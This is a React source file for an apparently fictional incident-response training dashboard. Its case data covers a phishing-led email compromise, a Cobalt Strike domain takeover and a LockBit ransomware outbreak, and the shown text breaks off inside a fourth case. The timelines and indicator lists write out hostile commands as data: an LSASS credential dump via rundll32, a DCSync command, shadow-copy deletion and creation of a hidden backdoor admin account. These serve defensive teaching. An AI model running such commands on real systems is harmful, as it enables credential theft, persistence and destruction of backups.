import { useState, useEffect, useRef } from "react";

/* ═══════════════════════════════════════════════════════════════════════════
   CORTEX — Digital Forensics & Incident Response Platform
   Version 5.0 — Definitive Build
   All bugs fixed. All UX gaps resolved. Design elevated.
═══════════════════════════════════════════════════════════════════════════ */

// ─── DESIGN SYSTEM ────────────────────────────────────────────────────────────
const T = {
  bg0: "#010306", bg1: "#050A10", bg2: "#08111C", bg3: "#0C1826",
  border: "#0C2030", borderHi: "#163550",
  t0: "#ECF4FF", t1: "#8BAFC8", t2: "#4A6678", t3: "#243344",
  cyan: "#00C8F0", cyanLo: "#004D5E",
  green: "#00F080", greenLo: "#003D22",
  red: "#FF2D55", redLo: "#5E0015",
  orange: "#FF8500", orangeLo: "#5E3000",
  yellow: "#FFCF00", yellowLo: "#5E4A00",
  purple: "#C840FF", purpleLo: "#4A0066",
  blue: "#3D88FF", blueLo: "#001A5E",
};

const SEV = { CRITICAL: T.red, HIGH: T.orange, MEDIUM: T.yellow, LOW: T.green, INFO: T.blue };
const ACTOR = {
  ATTACKER: T.red, MALWARE: "#FF5577", VICTIM: T.yellow,
  SOC: T.green, EDR: T.cyan, SIEM: T.blue, USER: T.t1,
  CISO: T.purple, "AP TEAM": T.orange, LOCKBIT: "#AA00EE",
};

// ─── FULL CASE DATA ───────────────────────────────────────────────────────────
const CASES = [
  {
    id:"IR-2024-001", title:"Operation Phantom Harvest", icon:"🎣",
    subtitle:"Phishing → OAuth Consent → M365 BEC",
    severity:"CRITICAL", category:"Business Email Compromise",
    status:"CLOSED", date:"2024-11-14", analyst:"J. Reeves",
    tlp:"AMBER", color:"#FF3366",
    dwell:"6 days", hosts:1, exfil:"847 emails", cost:"$240K prevented",
    exec:"A targeted spear-phishing campaign compromised CFO Marcus Webb's Microsoft 365 account on November 14, 2024. The attacker established OAuth token persistence, silently exfiltrated 847 emails including M&A correspondence over 6 days, and attempted a $240,000 wire fraud via internal impersonation. A finance analyst caught the missing dual-approval signature before the transfer executed.",
    impact:"$240,000 wire fraud prevented. 847 emails exfiltrated including M&A documents. Executive mailbox fully owned for 6 days. 2 additional C-suite OAuth apps found during threat hunt.",
    timeline:[
      {ts:"2024-11-14 08:23",actor:"ATTACKER",sev:"HIGH",ttp:"T1566.002",action:"Spear-phishing email sent to marcus.webb@acmecorp.com from acmec0rp-secure.com. Subject: 'Urgent: M365 Security Compliance Action Required'. Legitimate Microsoft branding cloned."},
      {ts:"2024-11-14 08:47",actor:"VICTIM",sev:"CRITICAL",ttp:"T1078.004",action:"CFO Webb clicks OAuth consent link. Grants 'O365 Security Scanner' (App ID: a7f3d912) full Mail.ReadWrite, Mail.Send, offline_access scopes. No MFA challenge — travel exemption active."},
      {ts:"2024-11-14 09:01",actor:"ATTACKER",sev:"HIGH",ttp:"T1114.002",action:"OAuth bearer token registered. Silent mailbox enumeration via Microsoft Graph API begins from Tor exit node 185.220.101.47. No authentication event generated."},
      {ts:"2024-11-14 09:15",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1114.003",action:"Inbox rule created via Graph API: forward all mail with 'invoice','wire','transfer','payment' to attacker-inbox@protonmail.com. Rule named 'Azure Security Alert' — hidden in OWA UI."},
      {ts:"2024-11-14–20 09:00",actor:"ATTACKER",sev:"HIGH",ttp:"T1114.002",action:"Silent exfiltration over 6 days: 847 emails harvested. M&A project 'Falcon', legal correspondence, bank wire instructions targeted. API calls: 2,847 (baseline: ~40/day)."},
      {ts:"2024-11-20 14:33",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1534",action:"Attacker impersonates Webb internally. AP Coordinator receives email requesting emergency $240,000 wire to 'new vendor' Finova Solutions LLC (attacker-controlled account at Pinnacle Bank)."},
      {ts:"2024-11-20 15:01",actor:"AP TEAM",sev:"LOW",ttp:"—",action:"Finance analyst Sarah Chen flags the request — dual CFO+Controller digital approval signature missing. Escalates to IT Security. Wire not processed."},
      {ts:"2024-11-20 15:14",actor:"SIEM",sev:"HIGH",ttp:"—",action:"Microsoft Sentinel fires: AnomalousMailboxRule + GraphAPI_HighVolume correlation. 2,847 Graph calls vs 40/day baseline. IR-2024-001 created. Analyst J.Reeves paged."},
      {ts:"2024-11-20 15:42",actor:"SOC",sev:"INFO",ttp:"—",action:"OAuth token a7f3d912 revoked via Azure AD. Inbox rule deleted. Webb account suspended and MFA re-enrollment forced. Bank alerted — wire blocked."},
      {ts:"2024-11-20 16:00",actor:"SOC",sev:"INFO",ttp:"—",action:"Threat hunt extended to all C-suite accounts. 2 additional unauthorized OAuth apps (same campaign) discovered and revoked. Incident contained."},
    ],
    iocs:[
      {type:"DOMAIN",val:"acmec0rp-secure.com",conf:"HIGH",ctx:"Phishing delivery domain — zero-width O character substitution"},
      {type:"DOMAIN",val:"finova-solutions-pay.com",conf:"HIGH",ctx:"Attacker-controlled money mule redirect domain"},
      {type:"EMAIL",val:"attacker-inbox@protonmail.com",conf:"HIGH",ctx:"Exfiltration forwarding destination"},
      {type:"IP",val:"185.220.101.47",conf:"MEDIUM",ctx:"Tor exit node — OAuth token registration and API calls"},
      {type:"IP",val:"91.108.4.12",conf:"MEDIUM",ctx:"Graph API enumeration source — residential proxy"},
      {type:"OAUTH_APP",val:"a7f3d912-bc44-4e1a-9f22-cc7890de1234",conf:"HIGH",ctx:"Malicious OAuth app: 'O365 Security Scanner' — registered 3 days before attack"},
      {type:"INBOX_RULE",val:"Name:'Azure Security Alert' → fwd protonmail",conf:"HIGH",ctx:"Persistence mechanism + live exfiltration conduit"},
    ],
    logs:[
      {src:"Azure AD Audit Log",lvl:"WARN",ts:"2024-11-14T08:47:12Z",raw:`OperationName : Add OAuth2PermissionGrant
Category      : ApplicationManagement
ResultStatus  : Success
InitiatedBy   : marcus.webb@acmecorp.com
Target        : O365 Security Scanner (a7f3d912-bc44-4e1a-9f22-cc7890de1234)
Scopes        : Mail.ReadWrite Mail.Send offline_access Contacts.Read
IPAddress     : 185.220.101.47
UserAgent     : Mozilla/5.0 (compatible; MSIE 10.0)
Location      : Unknown [Tor Exit Node — AbuseIPDB: 100/100]
ConditionalAccess: NOT APPLIED — legacy auth exemption (travel policy override)
RiskLevel     : HIGH [Identity Protection flagged — not acted on]
NOTE          : App registered 72hrs ago. Not in approved app inventory.
                Consent granted without admin awareness.`},
      {src:"Microsoft Graph API Audit",lvl:"ALERT",ts:"2024-11-14T09:15:44Z",raw:`Operation  : New-InboxRule
User       : marcus.webb@acmecorp.com (via OAuth: a7f3d912)
Source     : Graph API v1.0/me/mailFolders/inbox/messageRules
ClientIP   : 91.108.4.12
UserAgent  : python-requests/2.28.1 [NOT a Microsoft client]
Parameters :
  Name                    = "Azure Security Alert"
  SubjectOrBodyContains   = ["invoice","wire","payment","transfer","bank","ACH"]
  ForwardTo               = attacker-inbox@protonmail.com
  MarkAsRead              = true
  StopProcessingRules     = true
NOTE       : Rule created programmatically via API.
             Not visible in standard OWA rules UI — only in Graph explorer.
             MarkAsRead=true prevents Webb from seeing forwarded emails.`},
      {src:"Microsoft Sentinel — Alert",lvl:"CRITICAL",ts:"2024-11-20T15:14:03Z",raw:`AlertName  : AnomalousMailboxActivity_BEC_HighConfidence
Severity   : High
Entity     : marcus.webb@acmecorp.com
Signals    :
  [!] Graph API call volume: 2,847 (7d) vs baseline 38/day [73x anomaly]
  [!] Inbox rule forwarding to protonmail.com [non-corporate domain]
  [!] OAuth app 'O365 Security Scanner' not in approved catalog
  [!] App creation date: 2024-11-11 [3 days before phishing]
  [!] Source IPs: Tor exit nodes exclusively
TTP        : T1114.003 — Email Forwarding Rule
MITRE      : T1566.002, T1078.004, T1114.002, T1114.003, T1534
Action     : Incident IR-2024-001 created. Analyst: J.Reeves`},
    ],
    mitre:[
      {id:"T1566.002",name:"Spearphishing Link",tactic:"Initial Access",phase:1},
      {id:"T1078.004",name:"Cloud Accounts",tactic:"Defense Evasion",phase:2},
      {id:"T1114.002",name:"Remote Email Collection",tactic:"Collection",phase:3},
      {id:"T1114.003",name:"Email Forwarding Rule",tactic:"Exfiltration",phase:4},
      {id:"T1534",name:"Internal Spearphishing",tactic:"Lateral Movement",phase:4},
    ],
    rootCause:"1. No OAuth app governance — any user could consent to third-party apps without admin approval.\n2. No Conditional Access blocking unrecognized app registrations or Tor exit nodes.\n3. No SIEM rule for new inbox forwarding rules to external domains (added post-incident).\n4. CFO held travel MFA exemption that disabled location-based risk evaluation.\n5. No privileged account behavioral monitoring for executive mailboxes.",
    containment:["Revoked OAuth token a7f3d912 via Azure AD — immediate session termination","Deleted inbox forwarding rule 'Azure Security Alert'","Suspended CFO Webb account — forced MFA re-enrollment with FIDO2 hardware key","Blocked acmec0rp-secure.com and finova-solutions-pay.com at DNS firewall","Bank alerted — Pinnacle Bank froze Finova Solutions LLC account","Tenant-wide OAuth app audit — 2 additional malicious apps found and revoked"],
    remediation:["Implement Azure AD app governance: require admin pre-approval for all third-party OAuth consents","Enable Conditional Access: block all legacy auth protocols globally — no exceptions","Deploy Defender for Cloud Apps (CASB) with real-time inbox rule change alerting","Eliminate all MFA exemptions regardless of travel status — FIDO2 keys for all executives","Mandate digital dual-approval for all wire transfers > $5,000 with cryptographic signature","Deploy BEC simulation phishing campaigns quarterly for finance and C-suite staff"],
    lessons:"The entire attack used only Microsoft's legitimate OAuth APIs — no malware, no CVEs. OAuth abuse is the dominant BEC vector in 2024. The wire fraud was stopped by a human analyst following process, not by any security tool. This underscores that technical controls (OAuth governance) and process controls (dual approval) must work together. Detection occurred 6 days late; the forensic window would have closed had backups not preserved Graph audit logs.",
  },
  {
    id:"IR-2024-002", title:"Operation Iron Moth", icon:"🦠",
    subtitle:"Drive-by Download → Cobalt Strike C2 → DCSync",
    severity:"CRITICAL", category:"Advanced Persistent Threat",
    status:"CLOSED", date:"2024-10-03", analyst:"D. Kowalski",
    tlp:"RED", color:"#FF7700",
    dwell:"11 hours", hosts:4, exfil:"All domain hashes (DCSync)", cost:"$180K response",
    exec:"A drive-by download on a compromised vendor portal delivered a Cobalt Strike stager disguised as an Adobe Reader installer to WS-FINANCE-04. The Stage-1 loader performed process hollowing into explorer.exe, establishing a full C2 beacon over HTTPS. In 11 hours the attacker dumped LSASS credentials, performed pass-the-hash lateral movement to 3 hosts, Kerberoasted service accounts, and executed a DCSync attack from DC01 — extracting every domain password hash.",
    impact:"4 hosts compromised. Domain Admin achieved. All 847 domain password hashes exfiltrated via DCSync. Internal file shares (HR/Finance/Legal) accessed. Full forest recovery required.",
    timeline:[
      {ts:"2024-10-03 10:17",actor:"VICTIM",sev:"HIGH",ttp:"T1189",action:"User jsmith on WS-FINANCE-04 visits vendor-updates.acmesupply.net via Google search. Site compromised 48hrs prior via watering hole — serves exploit kit targeting Chrome."},
      {ts:"2024-10-03 10:19",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1203",action:"CVE-2023-4863 Chrome heap overflow exploited (v115, unpatched 3 weeks). AdobeReader_Update_v11.4.exe (Cobalt Strike stager) silently dropped and executed."},
      {ts:"2024-10-03 10:21",actor:"MALWARE",sev:"CRITICAL",ttp:"T1055.001",action:"Stage-1 performs process hollowing into explorer.exe (PID 1204). Shellcode decrypts Stage-2 beacon reflectively in memory. Zero files written to disk post-injection."},
      {ts:"2024-10-03 10:24",actor:"MALWARE",sev:"CRITICAL",ttp:"T1071.001",action:"Full Cobalt Strike 4.x beacon established. C2: cs-beacon.azurewebsites-update.net:443. Heartbeat: 60s ±20% jitter. HTTP Host header spoofed as 'windowsupdate.microsoft.com'."},
      {ts:"2024-10-03 11:05",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1003.001",action:"LSASS dump: rundll32.exe comsvcs.dll MiniDump 640 C:\\Windows\\Temp\\~tmp8A4F.dmp. 14 credential sets harvested including svc_backup (Domain Admin member)."},
      {ts:"2024-10-03 11:23",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1550.002",action:"Pass-the-hash to WS-ACCT-01 using svc_backup NTLM hash. Logon EventID 4624 LogonType:3, AuthPackage:NTLM, GUID:{00000000} — classic PtH signature."},
      {ts:"2024-10-03 12:41",actor:"ATTACKER",sev:"HIGH",ttp:"T1069.002",action:"SharpHound (Invoke-BloodHound) on WS-ACCT-01. Full AD graph enumeration. Identified shortest DA path: WS-FINANCE-04 → svc_backup → svc_sql (Kerberoastable, RC4) → DA group."},
      {ts:"2024-10-03 14:15",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1558.003",action:"Kerberoasting: 7 SPNs requested. svc_sql (RC4 TGS ticket) cracked offline with hashcat — 'SQL2019Service!' in 23 minutes on 4x GPU rig."},
      {ts:"2024-10-03 16:30",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1021.002",action:"Lateral movement to FS-SERVER-01 and MGMT-WS-02 via svc_sql. File share enumeration: \\\\FS-SERVER-01\\HR, \\Finance, \\Legal accessed. DLP bypassed — legitimate account."},
      {ts:"2024-10-03 18:30",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1003.006",action:"DCSync from DC01: lsadump::dcsync /all /csv. All 847 domain account hashes replicated to C2 over HTTPS tunnel. krbtgt hash captured — Golden Ticket capability achieved."},
      {ts:"2024-10-03 21:07",actor:"EDR",sev:"HIGH",ttp:"—",action:"CrowdStrike Falcon: LSASS_MEMORY_ACCESS + CS_BEACON_HTTP_JITTER + PROCESS_INJECTION_HOLLOW correlate. High-confidence Cobalt Strike cluster detection. SOC paged."},
      {ts:"2024-10-03 21:22",actor:"SOC",sev:"INFO",ttp:"—",action:"4 hosts network-isolated (quarantine VLAN via switch ACL). krbtgt rotated x2 (10hr gap). Forced domain-wide logout. All service account passwords rotated to 32-char random."},
    ],
    iocs:[
      {type:"SHA256",val:"4a8f3b912c7d1e6f... AdobeReader_Update_v11.4.exe",conf:"HIGH",ctx:"Cobalt Strike stager dropper — signed with stolen code-signing cert"},
      {type:"IP",val:"162.33.178.92",conf:"HIGH",ctx:"Cobalt Strike team server — attacker C2 infrastructure"},
      {type:"DOMAIN",val:"azurewebsites-update.net",conf:"HIGH",ctx:"C2 HTTPS channel — Azure impersonation (registered 1 week prior)"},
      {type:"DOMAIN",val:"vendor-updates.acmesupply.net",conf:"HIGH",ctx:"Watering hole delivery vector — compromised vendor subdomain"},
      {type:"PROCESS",val:"rundll32.exe comsvcs.dll MiniDump",conf:"HIGH",ctx:"LOTL LSASS credential dump — no custom tools needed"},
      {type:"NAMED_PIPE",val:"\\\\.\\pipe\\mojo.5688.8052.183894939787788877",conf:"HIGH",ctx:"Default Cobalt Strike named pipe pattern — unique per deployment"},
      {type:"MUTEX",val:"Global\\{28F7E3A1-B0D2-4C3E-9F12-AA1B7C3E5D78}",conf:"MEDIUM",ctx:"CS beacon mutex — persistence artifact"},
      {type:"REGISTRY",val:"HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command",conf:"HIGH",ctx:"UAC bypass via fodhelper — SYSTEM context obtained"},
    ],
    logs:[
      {src:"CrowdStrike Falcon EDR",lvl:"CRITICAL",ts:"2024-10-03T10:21:33Z",raw:`DetectionType  : ProcessHollowing + C2Beacon
Confidence     : HIGH (99.2% model score)
Host           : WS-FINANCE-04 (10.10.5.104)
ParentProcess  : AdobeReader_Update_v11.4.exe (PID:4421)
                 SHA256: 4a8f3b912c7d1e6f... [VirusTotal: 47/72]
TargetProcess  : explorer.exe (PID:1204)
Technique      : T1055.001 — Process Hollowing
CallChain      : VirtualAllocEx → WriteProcessMemory → CreateRemoteThread
NetworkConn    : 162.33.178.92:443 [HTTPS C2 — 60s heartbeat with 20% jitter]
C2Domain       : azurewebsites-update.net [Registered: 2024-09-26, Age: 7 days]
Action         : Dropper killed — Stage-2 already executing in explorer.exe memory
NOTE           : EDR prevention arrived ~2min too late — beacon already established`},
      {src:"Windows Security Event Log (Sysmon EID:10)",lvl:"ALERT",ts:"2024-10-03T11:05:12Z",raw:`EventID        : 10 — Process Access (Sysmon)
Host           : WS-FINANCE-04
SourceImage    : C:\\Windows\\System32\\rundll32.exe
TargetImage    : C:\\Windows\\System32\\lsass.exe (PID:640)
GrantedAccess  : 0x1FFFFF [PROCESS_ALL_ACCESS]
CallTrace      : ntdll.dll + C:\\Windows\\System32\\comsvcs.dll + MiniDumpWriteDump
CommandLine    : rundll32.exe comsvcs.dll MiniDump 640 C:\\Temp\\~tmp8A4F.dmp full
User           : ACMECORP\\jsmith
NOTE           : LSASS dumped to disk via LOL binary (comsvcs.dll).
                 14 credential sets in dump including svc_backup (DA member).`},
      {src:"Domain Controller Security Log (EID:4662)",lvl:"CRITICAL",ts:"2024-10-03T18:30:07Z",raw:`EventID        : 4662 — Directory Service Object Access
Host           : DC01.acmecorp.local
Object         : CN=ACMECORP,DC=acmecorp,DC=local (domainDNS)
AccessMask     : 0x100 [DS-Replication-Get-Changes-All]
SubjectAccount : svc_sql@acmecorp.local
ClientIP       : 10.10.8.22 (MGMT-WS-02)
NOTE           : DCSync — full domain replication performed by non-DC account.
                 All 847 NTLM hashes replicated including krbtgt.
                 Golden Ticket capability now in attacker's hands.
SEVERITY       : FOREST RECOVERY REQUIRED`},
    ],
    mitre:[
      {id:"T1189",name:"Drive-by Compromise",tactic:"Initial Access",phase:1},
      {id:"T1203",name:"Exploitation for Client Execution",tactic:"Execution",phase:2},
      {id:"T1055.001",name:"Process Hollowing",tactic:"Defense Evasion",phase:2},
      {id:"T1071.001",name:"Web Protocols C2",tactic:"Command & Control",phase:2},
      {id:"T1003.001",name:"LSASS Memory",tactic:"Credential Access",phase:3},
      {id:"T1550.002",name:"Pass the Hash",tactic:"Lateral Movement",phase:3},
      {id:"T1558.003",name:"Kerberoasting",tactic:"Credential Access",phase:3},
      {id:"T1021.002",name:"SMB/Windows Admin Shares",tactic:"Lateral Movement",phase:4},
      {id:"T1003.006",name:"DCSync",tactic:"Credential Access",phase:5},
    ],
    rootCause:"1. Chrome v115 unpatched — CVE-2023-4863 patch available 3 weeks prior, WSUS policy not enforced.\n2. No web proxy / content filtering — newly-registered C2 domain (7 days old) not blocked.\n3. svc_backup incorrectly added to Domain Admins — legacy misconfiguration, never audited.\n4. svc_sql used RC4 Kerberos encryption with 12-char password — trivially Kerberoastable.\n5. EDR prevented Stage-1 dropper but Stage-2 was already in memory — gap in memory protection.\n6. No network detection for DCSync-pattern traffic (high-volume AD replication from non-DC source).",
    containment:["Quarantined 4 hosts to isolation VLAN via switch ACL — no internet, no domain","Rotated krbtgt password twice (10-hour gap) — invalidates all existing Kerberos tickets/Golden Tickets","Forced domain-wide logout and password reset for all 847 accounts","Removed svc_backup from Domain Admins immediately — access reviewed","Disabled and renamed svc_sql — rotated to 32-char AES-256 Kerberos password","Blocked 162.33.178.92 and azurewebsites-update.net at perimeter firewall/DNS"],
    remediation:["Deploy web proxy with newly-registered domain blocking (<30 days) and URL categorization","Enforce browser auto-updates via Intune — zero tolerance for unpatched client CVEs","Conduct full privileged access review — remove all unnecessary Domain Admin memberships","Enforce AES-256 Kerberos for all service accounts — disable RC4 and DES globally","Deploy honeypot SPNs (HoneyToken Kerberoast) for immediate alerting on credential attacks","Enable Windows Credential Guard and LSASS Protection on all endpoints","Implement tiered admin model — DA accounts never log onto workstations"],
    lessons:"Domain Admin achieved from a browser exploit in under 8 hours. The decisive failure: svc_backup's unnecessary Domain Admin membership transformed a workstation compromise into a full domain takeover. Kerberoasting svc_sql was trivial due to RC4 encryption. The DCSync attack is the apex of Active Directory compromise — the only recovery option is a full krbtgt double-rotation and domain-wide password reset. A $180K incident caused by two misconfigurations that would take 30 minutes to fix.",
  },
  {
    id:"IR-2024-003", title:"Operation Black Frost", icon:"💀",
    subtitle:"Exposed RDP → 21-Day Dwell → LockBit 3.0 Outbreak",
    severity:"CRITICAL", category:"Ransomware",
    status:"REMEDIATED", date:"2024-09-18", analyst:"A. Nguyen",
    tlp:"RED", color:"#CC00FF",
    dwell:"21 days", hosts:359, exfil:"87 GB (double extortion)", cost:"$1.4M recovery",
    exec:"LockBit 3.0 ransomware detonated across all 359 domain-joined systems at 02:00 on September 18, 2024, following a 21-day silent intrusion. The attacker brute-forced an internet-exposed RDP endpoint, installed AnyDesk for persistent access, spent 3 weeks mapping the environment and destroying backups, exfiltrated 87GB via rclone, then deployed the ransomware payload via a modified Group Policy Object. Recovery required 18 days using air-gapped tape backups.",
    impact:"$1.4M recovery cost. 18-day operational disruption. 312 workstations + 47 servers encrypted. Manufacturing halted 4 days. 87GB under double-extortion threat. No ransom paid.",
    timeline:[
      {ts:"2024-08-28 03:14",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1110.001",action:"Brute force success on RDP port 3389 — internet-exposed. Host: JUMP-SERVER-01. Account: local 'administrator'. 847 failed attempts over 12 minutes. No lockout policy configured."},
      {ts:"2024-08-28 03:22",actor:"ATTACKER",sev:"HIGH",ttp:"T1219",action:"AnyDesk (custom MSI, modified ID) installed as Windows service for persistent RDP-independent access. Inbound firewall rule added. Set to auto-start on boot."},
      {ts:"2024-08-28 03:45",actor:"ATTACKER",sev:"HIGH",ttp:"T1136.001",action:"net user hacker$ H@cker2024! /add /active:yes — hidden backdoor local admin created. $ suffix prevents display in net user output."},
      {ts:"2024-08-28–09-15",actor:"ATTACKER",sev:"MEDIUM",ttp:"T1018",action:"21-day reconnaissance: Netscan Pro, ADRecon, SharpHound. Full network topology mapped. Backup infrastructure identified: VEEAM-SRV-01 on domain. Air-gapped tape robot in server room (no network access — noted and avoided)."},
      {ts:"2024-09-12 19:00",actor:"ATTACKER",sev:"HIGH",ttp:"T1078.002",action:"Mimikatz run on JUMP-SERVER-01 captures domain admin cached credentials. DA access established. All domain infrastructure now accessible."},
      {ts:"2024-09-15 22:00",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1490",action:"Backup destruction: Veeam job database wiped. vssadmin delete shadows /all /quiet via GPO script. wmic shadowcopy delete on all accessible hosts. Online backups destroyed."},
      {ts:"2024-09-18 01:30",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1048",action:"rclone.exe syncing \\\\FS-SERVER-01\\* to attacker SFTP at 194.165.16.98. 87.3 GB transferred in 91 minutes via AES-encrypted channel. Transferred data: HR, Finance, IP/R&D docs."},
      {ts:"2024-09-18 02:00",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1484.001",action:"LockBit3_x64.exe deployed via modified GPO 'Windows Update Policy' — pushed simultaneously to all 359 domain-joined hosts. Execution at 02:00 on all systems in sync."},
      {ts:"2024-09-18 02:15",actor:"LOCKBIT",sev:"CRITICAL",ttp:"T1486",action:"Mass encryption begins: 50,000+ file renames/minute. Extension: .lockbit3. Ransom note HLJkNskOq.README.txt dropped in every folder on every host."},
      {ts:"2024-09-18 06:45",actor:"USER",sev:"CRITICAL",ttp:"—",action:"First employees arrive. Encrypted files, locked screens, ransom notes. 200+ helpdesk calls in 15 minutes. Major Incident declared at 06:52."},
      {ts:"2024-09-18 07:30",actor:"CISO",sev:"INFO",ttp:"—",action:"Incident Command activated. All network segments manually isolated. External DFIR firm retained. FBI Cyber Division notified. Cyber insurance carrier engaged. Ransom demand: $2.3M BTC."},
    ],
    iocs:[
      {type:"FILE_EXT",val:".lockbit3",conf:"HIGH",ctx:"LockBit 3.0 encrypted file extension — victim-specific"},
      {type:"SHA256",val:"9fe3a1c7b2d4e8f1... LockBit3_x64.exe",conf:"HIGH",ctx:"LockBit 3.0 binary — signed with stolen Nvidia certificate"},
      {type:"IP",val:"185.220.101.34",conf:"HIGH",ctx:"RDP brute force source — Tor exit node"},
      {type:"IP",val:"194.165.16.98",conf:"HIGH",ctx:"Exfiltration SFTP server — attacker infrastructure"},
      {type:"TOOL",val:"rclone.exe v1.64.0 (renamed: svchost32.exe)",conf:"HIGH",ctx:"Data exfiltration — 87GB transferred"},
      {type:"TOOL",val:"AnyDesk.exe (custom MSI build 7.0.14)",conf:"HIGH",ctx:"Persistent remote access — day 1 persistence mechanism"},
      {type:"FILE",val:"HLJkNskOq.README.txt",conf:"HIGH",ctx:"LockBit 3.0 ransom note — filename randomized per victim"},
      {type:"CMD",val:"vssadmin delete shadows /all /quiet",conf:"HIGH",ctx:"Shadow copy destruction — anti-recovery"},
      {type:"GPO",val:"'Windows Update Policy' (modified by attacker)",conf:"HIGH",ctx:"Ransomware deployment mechanism — pushed to all hosts"},
    ],
    logs:[
      {src:"Windows Security Log — JUMP-SERVER-01",lvl:"CRITICAL",ts:"2024-08-28T03:14:22Z",raw:`EventID  : 4625 [Failed Logon] × 847 over 12 minutes
Then     : EventID 4624 [Successful Logon]
Account  : Administrator (local)
LogonType: 10 [RemoteInteractive — RDP]
SourceIP : 185.220.101.34 [Tor exit — AbuseIPDB: 100/100]
Duration : 00:03:01–03:14:09 [brute force window: 12 min 8 sec]
Tool     : NLBrute v1.2 [identified via request timing pattern]
NOTE     : No lockout policy on local admin accounts.
           JUMP-SERVER-01 had NO EDR installed — legacy server exemption.
           No geoblocking. Port 3389 open to 0.0.0.0/0 on perimeter firewall.`},
      {src:"SIEM QRadar — Ransomware Alert",lvl:"CRITICAL",ts:"2024-09-18T02:00:12Z",raw:`AlertName  : MASS_FILE_RENAME_RANSOMWARE_PATTERN
Severity   : Critical [auto-escalated to P1]
Scope      : 312 workstations, 47 servers [ALL monitored hosts]
Signals    :
  [!] vssadmin.exe delete shadows — 312 hosts simultaneously at 01:58
  [!] File rename rate: 52,400 ops/min [ANOMALY — baseline: 120/min]
  [!] New extension: .lockbit3 propagating across all file shares
  [!] Ransom note creation: HLJkNskOq.README.txt — 183,000 instances
  [!] GPO 'Windows Update Policy' modified 2024-09-15 [ANOMALY]
NOTE       : Alert generated AFTER encryption began.
             JUMP-SERVER-01 had no SIEM coverage — blind spot for 21 days.
             RDP brute force and AnyDesk install never detected.`},
    ],
    mitre:[
      {id:"T1110.001",name:"Password Guessing (RDP BF)",tactic:"Initial Access",phase:1},
      {id:"T1219",name:"Remote Access Software",tactic:"Persistence",phase:2},
      {id:"T1136.001",name:"Create Local Account",tactic:"Persistence",phase:2},
      {id:"T1078.002",name:"Domain Accounts",tactic:"Privilege Escalation",phase:3},
      {id:"T1490",name:"Inhibit System Recovery",tactic:"Impact",phase:4},
      {id:"T1048",name:"Exfiltration Over Alt Protocol",tactic:"Exfiltration",phase:4},
      {id:"T1484.001",name:"Group Policy Modification",tactic:"Defense Evasion",phase:5},
      {id:"T1486",name:"Data Encrypted for Impact",tactic:"Impact",phase:5},
    ],
    rootCause:"1. RDP port 3389 exposed directly to the internet — no VPN, no geoblocking, no MFA.\n2. No account lockout policy on local administrator accounts — brute force unconstrained.\n3. JUMP-SERVER-01 had no EDR and no SIEM coverage — 21-day dwell was completely invisible.\n4. Veeam backup server was on the same domain — DA access allowed attacker to destroy backups.\n5. Air-gapped tape backups existed but hadn't been tested in 6+ months.\n6. No network anomaly detection for off-hours bulk data movement (87GB at 01:30).",
    containment:["Manual network isolation — all segments disconnected by NOC team within 90 minutes","Forensic imaging of JUMP-SERVER-01 (chain of custody maintained)","Firewall rule: block ALL inbound RDP from internet — immediately enforced","FBI Cyber Division notified per CISA guidance — LockBit 3.0 confirmed via OSINT","Cyber insurance IR firm retained — DFIR team on-site within 8 hours","Air-gapped tape restoration begun — 18 days to full recovery"],
    remediation:["Eliminate internet-facing RDP entirely — mandate VPN + FIDO2 MFA for all remote access","Deploy EDR to 100% of assets — zero monitoring blind spots including legacy/servers","Implement 3-2-1-1 immutable backup rule — offsite + air-gapped + tested monthly","Isolate backup infrastructure from production domain — dedicated backup admin accounts","Account lockout policy: 5 failed attempts = 30-minute lockout with SIEM alert","Quarterly ransomware tabletop exercises including full network isolation simulation","Network segmentation: microsegmentation between OT/IT and between critical systems"],
    lessons:"A $1.4M disaster caused by port 3389 being open to the internet — an elementary misconfiguration. The 21-day dwell was entirely preventable with basic EDR coverage. The most expensive single failure: backup architecture sharing the domain with production. The attacker understood the environment better than the defenders did. Air-gapped tape backups prevented ransom payment but at enormous cost. LockBit 3.0 is a RaaS operation; this was not a sophisticated threat actor — it was a failure of fundamentals.",
  },
  {
    id:"IR-2024-004", title:"Operation Serpent Shell", icon:"🐍",
    subtitle:"Stolen VPN Creds → PowerShell LOTL → Domain Admin",
    severity:"HIGH", category:"Living off the Land",
    status:"CLOSED", date:"2024-12-01", analyst:"M. Torres",
    tlp:"AMBER", color:"#00EE77",
    dwell:"4 hours 28 min", hosts:2, exfil:"None confirmed", cost:"$45K response",
    exec:"An attacker using VPN credentials purchased on a dark web marketplace for $15 gained access to developer workstation DEV-WS-07. Using exclusively built-in Windows tools (PowerShell, WMI, sc.exe, net.exe) — zero custom malware — the attacker disabled Windows Defender via a misconfigured GPO exception, exploited an unquoted service path for SYSTEM privilege escalation, created a hidden backdoor admin account, and achieved Domain Admin via Kerberoasting in 2 hours 42 minutes. Detection came from PowerShell Script Block log anomalies in Sentinel.",
    impact:"Domain Admin access for 4 hours 28 minutes. Security tooling disabled on 2 hosts. No confirmed data exfiltration. Full remediation within 8 hours. $45K in IR costs.",
    timeline:[
      {ts:"2024-12-01 14:02",actor:"ATTACKER",sev:"HIGH",ttp:"T1078",action:"VPN auth from 45.142.212.100 using dev.user / Winter2023! — credentials purchased on dark web marketplace for $15. Account compromised in 2023 breach, password never rotated."},
      {ts:"2024-12-01 14:08",actor:"ATTACKER",sev:"MEDIUM",ttp:"T1033",action:"Enumeration: whoami /all, net user /domain, net localgroup administrators, ipconfig /all, systeminfo, tasklist /SVC, wmic product get name. Low and slow — no bulk queries."},
      {ts:"2024-12-01 14:15",actor:"ATTACKER",sev:"MEDIUM",ttp:"T1082",action:"sc query type= all — identifies 'ACME Updater Service' with unquoted binary path: C:\\Program Files\\ACME Software\\Updater\\bin\\ACMEUpdater.exe. Privilege escalation vector confirmed."},
